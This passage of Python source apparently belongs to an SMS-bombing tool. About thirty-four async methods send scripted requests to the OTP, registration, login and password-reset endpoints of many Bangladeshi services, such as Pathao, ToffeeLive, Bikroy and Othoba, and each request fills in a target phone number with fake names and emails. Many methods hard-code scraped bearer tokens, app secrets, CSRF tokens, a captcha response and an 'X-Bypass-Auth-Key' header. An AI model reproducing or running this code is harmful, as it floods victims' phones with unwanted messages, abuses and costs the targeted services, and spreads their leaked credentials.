            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_122(self):
        url = "https://cms.beta.praavahealth.com/api/v2/user/register/"
        return await self._execute_dex_api(
            'API124 - Praava Health Register',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json', 'Referer': 'https://www.praavahealth.com/'},
            body_type='JSON',
            body_data=None,
            body_json='{"patient_name":"{randomName}","email":"user{phone}@gmail.com","mobile":"{phone}","genderid":"1","dob":"1995-01-01","address":"d","division":"Dhaka","district":"Dhaka","upazila":"Dhanmondi","registrationtype":"1739063","patienttypeid":"3831289"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_123(self):
        url = "https://coreapi.shadhinmusic.com/api/v5/otp/otpreq"
        return await self._execute_dex_api(
            'API125 - Shadhin Music OTP Req',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}","user":"sh@dHinOTP","servicename":"Shadhin Music","action":"Registration"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_124(self):
        url = "https://core.easy.com.bd/api/v1/registration"
        return await self._execute_dex_api(
            'API126 - Easy.com.bd Registration',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'Referer': 'https://easy.com.bd/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{randomName}","email":"user{phone}@gmail.com","mobile":"{phone}","password":"boss#2022","password_confirmation":"boss#2022","device_key":"9a28ae67c5704e1fcb50a8fc4ghjea4d"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_125(self):
        url = "https://fundesh.com.bd/api/auth/generateOTP?service_key="
        return await self._execute_dex_api(
            'API127 - Fundesh Generate OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_126(self):
        url = "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php"
        return await self._execute_dex_api(
            'API128 - Paperfly Registration Request',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'device_identifier': 'undefined', 'device_name': 'undefined', 'origin': 'https://go.paperfly.com.bd', 'pragma': 'no-cache', 'referer': 'https://go.paperfly.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"full_name":"{randomName}","company_name":"{randomName}","email_address":"{randomName}@gmail.com","phone_number":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_127(self):
        url = "https://api.motionview.com.bd/api/send-otp-phone-signup"
        return await self._execute_dex_api(
            'API129 - Motionview Send OTP Signup',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json', 'origin': 'https://motionview.com.bd', 'referer': 'https://motionview.com.bd/'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_128(self):
        url = "https://gateway.otithee.com/api/v1/generate-otp"
        return await self._execute_dex_api(
            'API130 - Otithee Generate OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'content-type': 'application/json', 'origin': 'https://otithee.com', 'referer': 'https://otithee.com/'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile_number":"{phone}","request_type":"registration"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_129(self):
        url = "https://api.rootsedulive.com/v2/auth/register"
        return await self._execute_dex_api(
            'API131 - Rootsedulive Register',
            url,
            method='POST',
            headers={'Accept': 'application/json', 'Content-Type': 'application/json', 'Origin': 'https://app.rootsedulive.com', 'Referer': 'https://app.rootsedulive.com/'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{randomName}","phone":"{phone}","email":"user{phone}@gmail.com","password":"Sojib12345"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_130(self):
        url = "https://steadfast.com.bd/register/otp"
        return await self._execute_dex_api(
            'API132 - Steadfast Register OTP',
            url,
            method='POST',
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://steadfast.com.bd', 'pragma': 'no-cache', 'referer': 'https://steadfast.com.bd/register', 'sec-fetch-user': '?1', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='FORM_DATA',
            body_data={'_token': 'Ir19GjX1RBQ3gMJEO2KqqLbOHCDCgQ06oJ6S1m0y', 'b_name': '{randomName}', 'f_name': '{randomName}', 'address': '{randomName}', 'mobile': '{phone}', 'email': '{randomName}12@gmail.com', 'password': 'Rakib123456', 'password_confirmation': 'Rakib123456'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_131(self):
        url = "https://prod-services.toffeelive.com/sms/v1/subscriber/otp"
        return await self._execute_dex_api(
            'API134 - ToffeeLive Subscriber OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJodHRwczovL3RvZmZlZWxpdmUuY29tIiwiY291bnRyeSI6IkJEIiwiZF9pZCI6ImM2YzY5YWM1LTUwZDQtNGM3Yi05MDZlLTkxZTA1ZmM5YWQzZSIsImV4cCI6MTc4NjQ4MDIyMywiaWF0IjoxNzgzODUwNDIzLCJpc3MiOiJ0b2ZmZWVsaXZlLmNvbSIsImp0aSI6IjYyNGY5OWVmLTc4YzEtNDgwMS04MjZlLTQ1M2UyYTZkMzkxYl8xNzgzODUwNDIzIiwicHJvdmlkZXIiOiJ0b2ZmZWUiLCJyX2lkIjoiYzZjNjlhYzUtNTBkNC00YzdiLTkwNmUtOTFlMDVmYzlhZDNlIiwic19pZCI6ImM2YzY5YWM1LTUwZDQtNGM3Yi05MDZlLTkxZTA1ZmM5YWQzZSIsInRva2VuIjoiYWNjZXNzIiwidHlwZSI6ImRldmljZSJ9.JAcYa8lzv2GPh7cgj-sg7RQMT_tvszn8l8qmnsj4085M5sRLRNLCi5U1kqJb2QhtiWu1Xwuvps3IYEwUcIK_Rw', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://toffeelive.com', 'pragma': 'no-cache', 'referer': 'https://toffeelive.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"target":"{phone}","resend":false}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_132(self):
        url = "https://prod-services.toffeelive.com/sms/v1/subscriber/signup"
        return await self._execute_dex_api(
            'API135 - ToffeeLive Subscriber Signup',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJodHRwczovL3RvZmZlZWxpdmUuY29tIiwiY291bnRyeSI6IkJEIiwiZF9pZCI6ImM2YzY5YWM1LTUwZDQtNGM3Yi05MDZlLTkxZTA1ZmM5YWQzZSIsImV4cCI6MTc4NjQ4MDIyMywiaWF0IjoxNzgzODUwNDIzLCJpc3MiOiJ0b2ZmZWVsaXZlLmNvbSIsImp0aSI6IjYyNGY5OWVmLTc4YzEtNDgwMS04MjZlLTQ1M2UyYTZkMzkxYl8xNzgzODUwNDIzIiwicHJvdmlkZXIiOiJ0b2ZmZWUiLCJyX2lkIjoiYzZjNjlhYzUtNTBkNC00YzdiLTkwNmUtOTFlMDVmYzlhZDNlIiwic19pZCI6ImM2YzY5YWM1LTUwZDQtNGM3Yi05MDZlLTkxZTA1ZmM5YWQzZSIsInRva2VuIjoiYWNjZXNzIiwidHlwZSI6ImRldmljZSJ9.JAcYa8lzv2GPh7cgj-sg7RQMT_tvszn8l8qmnsj4085M5sRLRNLCi5U1kqJb2QhtiWu1Xwuvps3IYEwUcIK_Rw', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://toffeelive.com', 'pragma': 'no-cache', 'referer': 'https://toffeelive.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"{phone}"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_133(self):
        url = "https://tethys.trucklagbe.com/tl_gateway/tl_login/128/checkUserStatus"
        return await self._execute_dex_api(
            'API136 - Truck Lagbe Check User Status',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://trucklagbe.com', 'Referer': 'https://trucklagbe.com/', 'X-Bypass-Auth-Key': 'b6253a42-50bf-444a-8017-cd1319f4e79b-b280108f-3bdc-4ea7-964e-07e841cb5c90'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_134(self):
        url = "https://api.englishmojabd.com/api/v1/auth/login"
        return await self._execute_dex_api(
            'API138 - English Moja BD Login',
            url,
            method='POST',
            headers={'Content-Type': 'application/json', 'Origin': 'https://www.englishmojabd.com', 'Referer': 'https://www.englishmojabd.com/'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"+880{phone}"}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_135(self):
        url = "https://api.pathao.com/v2/auth/register"
        return await self._execute_dex_api(
            'API139 - Pathao Register',
            url,
            method='POST',
            headers={'App-Agent': 'ride/android/531', 'Android-OS': '12', 'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/5.1.0'},
            body_type='JSON',
            body_data=None,
            body_json='{"country_prefix":"880","national_number":"{phone}","country_id":1}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_136(self):
        url = "https://web.tallykhata.com/api/auth/init"
        return await self._execute_dex_api(
            'API140 - TallyKhata Auth Init',
            url,
            method='POST',
            headers={'Authorization': 'Basic c3luY191c2VyOlQhQjdZI0E5Jm48Y3M3QGM=', 'api-version': '1.0', 'app-version-code': '252', 'NP-AndroidId': '878be89623860a9d', 'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/4.9.2'},
            body_type='JSON',
            body_data=None,
            body_json='{"app_version_number":252,"bp_code":"","device_id":"c525b81c-633a-4c52-9169-fbc989a31f1f","mobile":"{phone}","request_type":"LOGIN"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_137(self):
        url = "https://npapigwnew.nobopay.com/api/v2/tp/registration/otp/send"
        return await self._execute_dex_api(
            'API141 - NoboPay Registration OTP',
            url,
            method='POST',
            headers={'NP-Uuid': 'e7708d84-14a7-48c3-942d-dbbe3954d9f9', 'NP-AndroidId': 'ea29917ab01b1ba4', 'NP-AppVersion': '2.0.1', 'NP-DeviceModel': 'sdk_gphone64_x86_64', 'NP-AndroidVersion': '31', 'NP-AppVersionCode': '57', 'X-Request-Id': 'ea29917ab01b1ba4:TP_ANDROID:15102983514600', 'X-App-Secret': 'Z9xkVFGpbi5hQ42yPtpv7T0b94cyccmLcdpxKcWTUZM', 'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/4.12.0'},
            body_type='JSON',
            body_data=None,
            body_json='{"app_type":"CUSTOMER","device_type":"ANDROID","mobile_number":"{phone}","uuid":"e7708d84-14a7-48c3-942d-dbbe3954d9f9"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_138(self):
        url = "https://distribution.hishabee.business/api/app/v1/auth/number-check"
        return await self._execute_dex_api(
            'API142 - Hishabee Number Check',
            url,
            method='POST',
            headers={'authorization': 'Bearer', 'platform': 'APP', 'locale': 'bn', 'accept': 'application/json', 'app_version': '2001018', 'content-type': 'application/json; charset=UTF-8', 'user-agent': 'okhttp/4.11.0'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile_number":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_139(self):
        url = "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en"
        return await self._execute_dex_api(
            'API146 - Deeptoplay Login (curl txt dup)',
            url,
            method='POST',
            headers={'Accept': 'application/json', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/json', 'Origin': 'https://www.deeptoplay.com', 'Pragma': 'no-cache', 'Referer': 'https://www.deeptoplay.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"number":"{phone}"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_140(self):
        url = "https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0"
        return await self._execute_dex_api(
            'API148 - Shomvob OTP (curl txt bearer)',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,bn;q=0.8', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY1OTg5NTcwOH0.IOdKen62ye0N9WljM_cj3Xffmjs3dXUqoJRZ_1ezd4Q', 'content-type': 'application/json', 'origin': 'https://app.shomvob.co', 'referer': 'https://app.shomvob.co/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_141(self):
        url = "https://app.eonbazar.com/api/auth/register"
        return await self._execute_dex_api(
            'API152 - Eonbazar Register (curl txt body)',
            url,
            method='POST',
            headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36', 'Content-Type': 'application/json', 'carttoken': '5d7bcfdb-27ae-453f-a4b9-6cf94da73032', 'ordersource': 'web', 'origin': 'https://eonbazar.com', 'referer': 'https://eonbazar.com/', 'x-requested-with': 'XMLHttpRequest'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"{phone}","name":"{randomName}","password":"Soji12345","email":"user{phone}@gmail.com"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_142(self):
        url = "https://api.kabbik.com/v1/auth/otpnew2"
        return await self._execute_dex_api(
            'API153 - Kabbik otpnew2 (curl txt passKey)',
            url,
            method='POST',
            headers={'Accept': '*/*', 'Origin': 'https://kabbik.com', 'Referer': 'https://kabbik.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoiMjgyMCIsInJvbGUiOjEsImlhdCI6MTY2NTc0NjIyNX0.dSY47sipaGTI_OtsysFWw_kaKZKWHWRtp4vklstVgVc', 'content-type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"msisdn":"{phone}","currentTimeLong":1776555161341,"passKey":"jGqVcHRqdsCzpoAI"}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_143(self):
        url = "https://api.kormi24.com/graphql"
        return await self._execute_dex_api(
            'API154 - Kormi24 sendOTP (curl txt hash+additional)',
            url,
            method='POST',
            headers={'accept': '*/*', 'content-type': 'application/json', 'origin': 'https://kormi24.com', 'referer': 'https://kormi24.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"operationName":"sendOTP","variables":{"type":1,"mobile":"{phone}","additional":"{\\"user_agent\\":\\"web\\",\\"mobile\\":\\"{phone}\\"}","hash":"c3976a8ac10107147ef44910c80452e4f0313bceb29b3389d2c47f508f224ccc"},"query":"mutation sendOTP($mobile: String!, $type: Int!, $additional: String, $hash: String!) { sendOTP(mobile: $mobile, type: $type, additional: $additional, hash: $hash) { status message __typename } }"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_144(self):
        url = "https://prod.saralifestyle.com/api/Master/SendTokenV1"
        return await self._execute_dex_api(
            'API155 - Sara Lifestyle SendToken (curl cf-turnstile)',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'content-type': 'application/json', 'cf-turnstile-response': '1.uGoS6AcrhsspWVP8jlKCbSPjrTW1IGCzkces_LrSKci2awf5GuhSAYZw2wUBldInoIjBuT9FCbrMzuH937StVQelMgEZoSLaP4AfEHC2rc_uJw4XsSMVFwFfQl_BSzmQlEPqCpmd-A9ObJXr-xTkDjmMdaVhtxjG7wbA3vZT3fMhqAXeez7ZxRoC1-d_UZ2Zw7Ml0byh_yUTpU01RY0zbhhxRGwpT2dFzjmWjJhtPCAV4RnzIVjQlUVwyfts2XfbilQ_cvyvKWfu1tTz1UIpydAB_k0V9kMGPPqr8srpLsEa5SUonunggVmOMYL3rybTcOOhFiPv71PXQg_E-NInvgCpxUPTI8xfJ3A6_rAZ8XKqgzk-7qi8Mzdn5-VY9J_L926z6hwImsfwwX4s7FeEto9TYU5tYKRwcPhmIVe49yM.5SgpKo_zlPBW09itx2b39w.8cf5a6a7131ae3ad17c01842b8dc993df6fbc7601ab022e18f1389cd8a20d645', 'origin': 'https://saralifestyle.com', 'referer': 'https://saralifestyle.com/'},
            body_type='JSON',
            body_data=None,
            body_json='{"userContactNo":"{phone}","userType":"customer","actionFor":"r"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_145(self):
        url = "https://api.arogga.com/auth/v1/sms/send?f=web&b=Chrome&v=150.0.0.0&os=Windows&osv=10.0"
        return await self._execute_dex_api(
            'API161 - Api OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'origin': 'https://www.arogga.com', 'pragma': 'no-cache', 'referer': 'https://www.arogga.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='FORM_DATA',
            body_data={'mobile': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_146(self):
        url = "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/{phone}"
        return await self._execute_dex_api(
            'API162 - Api OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://cinematic.mobi', 'pragma': 'no-cache', 'referer': 'https://cinematic.mobi/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"headers":{"Content-Type":"application/json","Access-Control-Allow-Origin":"*","Authorization":"Bearer 1pake4mh5ln64h5t26kpvm3iri"}}',
            phone_format='WITH_880',
        )

    @smart_api
    async def api_dex_sms_147(self):
        url = "https://apiv1.bdtickets.com/api/v1/auth/otp/send"
        return await self._execute_dex_api(
            'API163 - Apiv1 OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzZXNzaW9uX2lkIjoiMzc1YjEzODgtMDNkYi00ZDkxLTlmOWEtNjk2MGVjMjEyMDAyIiwiaXNfYW5vbnltb3VzIjp0cnVlLCJ0b2tlbl92ZXJzaW9uIjoxLCJyb2xlcyI6W10sInBlcm1pc3Npb25zIjpbXSwianRpIjoiNGE0ZDVmOWUtMjFmMi00YzVlLWEzNGQtM2UzMTg0ODdhZjM2IiwiaWF0IjoxNzgzODQ5Mjc2LCJleHAiOjE3ODQ0NTQwNzZ9.aSZw4kTNt1wZUhrPIkcMu_iwVWKs0EU3FQv5u5ekGjQ', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://bdtickets.com', 'pragma': 'no-cache', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-channel': 'direct', 'x-platform': 'web'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_148(self):
        url = "https://othoba.com/register?returnurl=%2F"
        return await self._execute_dex_api(
            'API164 - Othoba OTP',
            url,
            method='POST',
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://othoba.com', 'pragma': 'no-cache', 'referer': 'https://othoba.com/register?returnUrl=%2F', 'sec-fetch-user': '?1', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='FORM_DATA',
            body_data={'Phone': '{phone}', 'gender': 'on', 'FirstName': 'MD', 'LastName': 'RAKIB', 'DateOfBirthDay': '16', 'DateOfBirthMonth': '2', 'DateOfBirthYear': '1998', 'Newsletter': 'false', 'Password': 'Md{randomName}12', 'ConfirmPassword': 'Md{randomName}12', '__RequestVerificationToken': 'CfDJ8Ow-GyVeLzlApKCwirnRg4foUzwVtly5qKvc9p_UH-aiHVnN3cxbUNwzHCDkkGrA6vYgriMndLz2Kih0yO5NgohuhaSdVsI3J-pgJQ2uK2-sx_fRi0YLGBpO9H8O6L98gQdLYz-WnYIRdD9kBedqWaM'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_149(self):
        url = "https://othoba.com/registerresult/5?returnUrl=%2F&phoneNumber={phone}"
        return await self._execute_dex_api(
            'API165 - Othoba OTP',
            url,
            method='GET',
            headers={'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'pragma': 'no-cache', 'referer': 'https://othoba.com/register?returnUrl=%2F', 'sec-fetch-user': '?1', 'upgrade-insecure-requests': '1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_150(self):
        url = "https://www.wafilife.com/api/auth/send-otp"
        return await self._execute_dex_api(
            'API166 - Wafilife OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.wafilife.com', 'pragma': 'no-cache', 'referer': 'https://www.wafilife.com/signin?redirect=%2Fmy-account', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobileNumber":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_151(self):
        url = "https://api.chardike.com/api/3f8d1e74-9a5c-4f2d-a7b1-6c8e2d91f4ab/"
        return await self._execute_dex_api(
            'API167 - Api OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://chardike.com', 'pragma': 'no-cache', 'referer': 'https://chardike.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}","otp_type":"login","from_request":"web"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_152(self):
        url = "https://www.salextra.com.bd/customer/checkusernameavailabilityonregistration"
        return await self._execute_dex_api(
            'API168 - Salextra OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/javascript, */*; q=0.01', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'origin': 'https://www.salextra.com.bd', 'pragma': 'no-cache', 'referer': 'https://www.salextra.com.bd/register?returnUrl=%2F', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-requested-with': 'XMLHttpRequest'},
            body_type='FORM_DATA',
            body_data={'username': '{phone}', 'loginType': 'MOBILE', '__RequestVerificationToken': 'CfDJ8FOTyJScrYpDtOrUuTLHGff6f4L5fpXN0VNF43Nb2lcbIvAh0GT4i5XRvv0qp77u9rKSdHGZK7z2pw3ZOpE2giG0pO_ktwBkTAhSmEw2PV0zzVN4BL6Y0jROkDBTPbo23YoehzIRnQVn6OuJj-gj9EU'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_153(self):
        url = "https://sundora.com.bd/apps/auth/api/otp/send"
        return await self._execute_dex_api(
            'API169 - Sundora OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://sundora.com.bd', 'pragma': 'no-cache', 'referer': 'https://sundora.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-otp-token': 'ba434a3987e5d59528c8632da91493746add9a831cda407a6731e5e3af806775'},
            body_type='JSON',
            body_data=None,
            body_json='{"phoneNumber":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_154(self):
        url = "https://bikroy.com/api_web/v1/reset_password"
        return await self._execute_dex_api(
            'API170 - Bikroy OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://bikroy.com', 'pragma': 'no-cache', 'referer': 'https://bikroy.com/forgot-password.html', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-csrf-token': 'IjA4MzlhOGEzM2FmNWY0Yzg0ZmNlMDA5NjQ4M2IxYzdhMzE5ODZmY2Ii.alNphg.KU9Jm0fNtI9-aJZpFfViaKNDRQA', 'x-page-rid': 'a19f4b262815d8ae-DAC-3eaac398aea'},
            body_type='JSON',
            body_data=None,
            body_json='{"email_or_phone":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_155(self):
        url = "https://bikroy.com/api_web/v1/change_password/sms_code"
        return await self._execute_dex_api(
            'API171 - Bikroy OTP',
            url,
            method='POST',
